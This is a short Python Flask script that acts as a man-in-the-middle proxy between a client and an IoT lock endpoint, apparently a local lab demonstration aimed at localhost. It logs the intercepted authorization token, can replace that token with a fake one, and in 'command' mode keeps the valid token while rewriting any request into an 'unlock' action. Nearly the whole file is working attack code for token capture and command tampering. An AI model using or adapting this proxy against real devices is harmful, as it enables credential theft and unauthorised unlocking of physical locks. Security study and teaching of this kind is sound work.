import requests
import sys
from flask import Flask, request

app = Flask(__name__)           # creates attacker server

TARGET = "http://127.0.0.1:5001/unlock"     # real IoT device endpoint

mode = sys.argv[1] if len(sys.argv) > 1 else "intercept"

@app.route("/unlock", methods=["POST"])     # same endpoint as IoT device

def mitm():
    token = request.headers.get("Authorization")    # intercepts authentication token
    print(f"[MITM] Intercepted Token: {token}")     # logs token in terminal

    # Mode 1: Interception
    if mode == "intercept":
        print("[MODE] Passive Interception (no modification)")

        # forward original token and request unchanged
        modified_token = token  
        payload = request.json if request.json else {"action": "lock"}

    # Mode 2: Token Manipulation
    elif mode == "token":
        print("[MODE] Token manipulation")

        # replace valid token with fake one
        modified_token = "FAKE_TOKEN"
        print(f"[MITM] Modified Token: {modified_token}")

        # keep original request data (no command change)
        payload = request.json if request.json else {"action": "lock"}

    # Mode 3: Command Manipulation
    elif mode == "command":
        print("[MODE] Command Manipulation")

        # keep valid token so authentication succeeds
        modified_token = token

        # extract original command sent by client
        original_action = request.json.get("action") if request.json else "unknown"
        print(f"[MITM] Original action: {original_action}")

        # modify command
        payload = {"action": "unlock"}
        print(f"[MITM] Modified action: unlock")

    # Invalid Entry
    else:
        return "Invalid mode selection"
    
    # forward request to real IoT device
    response = requests.post(
        TARGET,
        headers={"Authorization": modified_token},
        json=payload
    )

    # return response back to client
    return response.text

app.run(port=5000)